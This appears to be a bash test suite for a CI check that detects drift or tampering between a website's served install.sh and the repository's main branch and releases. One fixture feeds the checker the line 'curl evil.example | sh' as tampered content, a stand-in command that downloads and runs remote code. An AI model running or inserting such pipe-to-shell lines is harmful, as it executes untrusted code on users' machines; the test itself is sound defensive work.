#!/usr/bin/env bash
# .github/scripts/check-install-sync.sh: the lag right after a release passes, lasting drift fails (#129).
# Each case builds a small repo whose install.sh commits have set ages, then checks a served file.
# Usage: bash tests/install/sync.sh [path/to/check-install-sync.sh]
# Exit 0 when every case passes, 1 otherwise (each failure printed as "FAIL <case>: <why>").
set -uo pipefail
cd "$(git rev-parse --show-toplevel)"
CHECK=$(realpath "${1:-.github/scripts/check-install-sync.sh}")
WF=$PWD/.github/workflows/install-sync.yml
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
fail=0

# commit <repo> <minutes ago> <install.sh content>
commit() {
  local at; at="@$(( $(date +%s) - $2 * 60 )) +0000"
  printf '%s\n' "$3" > "$1/install.sh"
  git -C "$1" add install.sh
  GIT_AUTHOR_DATE=$at GIT_COMMITTER_DATE=$at git -C "$1" -c user.name=t -c user.email=t@example.com \
    -c commit.gpgsign=false -c core.hooksPath=/dev/null commit -q -m "$3"
}
# expect <case> <want exit> <want text> <repo> <served content> [content of the released file]
expect() {
  local out rc
  printf '%s\n' "$5" > "$work/served.sh"; rm -f "$work/released.sh"
  [ $# -lt 6 ] || printf '%s\n' "$6" > "$work/released.sh"
  out=$(cd "$4" && bash "$CHECK" "$work/served.sh" "$work/released.sh" 2>&1); rc=$?
  if [ "$rc" != "$2" ]; then echo "FAIL $1: exit $rc, want $2"; echo "$out" | sed 's/^/    /'; fail=1
  elif ! grep -qF -- "$3" <<<"$out"; then echo "FAIL $1: no \"$3\" in the output"; echo "$out" | sed 's/^/    /'; fail=1
  else echo "  ok $1"; fi
}

r=$work/repo; git init -q "$r"
commit "$r" 20000 'TAG="v1"'; commit "$r" 9000 'TAG="v2"'; commit "$r" 50 'TAG="v3"'
expect "in sync" 0 "serves install.sh from main" "$r" 'TAG="v3"'
expect "lag 50 minutes after a release" 0 "::notice::" "$r" 'TAG="v2"'
expect "two releases behind" 1 "::error::forge.nxtg.ai/install.sh is behind main" "$r" 'TAG="v1"'
expect "bytes main never had, right after a release" 1 "is not any version" "$r" 'curl evil.example | sh'
expect "the site forwards to a release that main does not pin yet" 0 "of the latest release" "$r" 'TAG="v4"' 'TAG="v4"'
expect "bytes of no release and not of main" 1 "nor the latest release's" "$r" 'TAG="v5"' 'TAG="v4"'
expect "the site has its own copy, a release has the file" 0 "serves install.sh from main" "$r" 'TAG="v3"' 'TAG="v4"'

r=$work/edge; git init -q "$r"
commit "$r" 9000 'TAG="v1"'; commit "$r" 715 'TAG="v2"'
expect "lag just inside 12 hours" 0 "::notice::" "$r" 'TAG="v1"'
r=$work/late; git init -q "$r"
commit "$r" 9000 'TAG="v1"'; commit "$r" 725 'TAG="v2"'
expect "drift that lasts past 12 hours" 1 "::error::forge.nxtg.ai/install.sh is behind main" "$r" 'TAG="v1"'
# A newer release must not restart the clock for a site that is still on v1.
commit "$r" 5 'TAG="v3"'
expect "lasting drift, then another release" 1 "::error::forge.nxtg.ai/install.sh is behind main" "$r" 'TAG="v1"'

git clone -q --depth=1 "file://$r" "$work/shallow"
expect "shallow checkout" 1 "fetch-depth: 0" "$work/shallow" 'TAG="v1"'

# The compare job must run this check on a full clone.
job=$(sed -n '/^  compare:/,/^  no-api-install:/p' "$WF")
if grep -q 'fetch-depth: 0' <<<"$job" && grep -q 'check-install-sync.sh served.sh released.sh' <<<"$job"; then echo "  ok workflow runs the check"
else echo "FAIL workflow: the compare job does not run check-install-sync.sh on a full clone"; fail=1; fi

[ "$fail" = 0 ] && echo "install sync: PASS" || echo "install sync: FAIL"
exit "$fail"
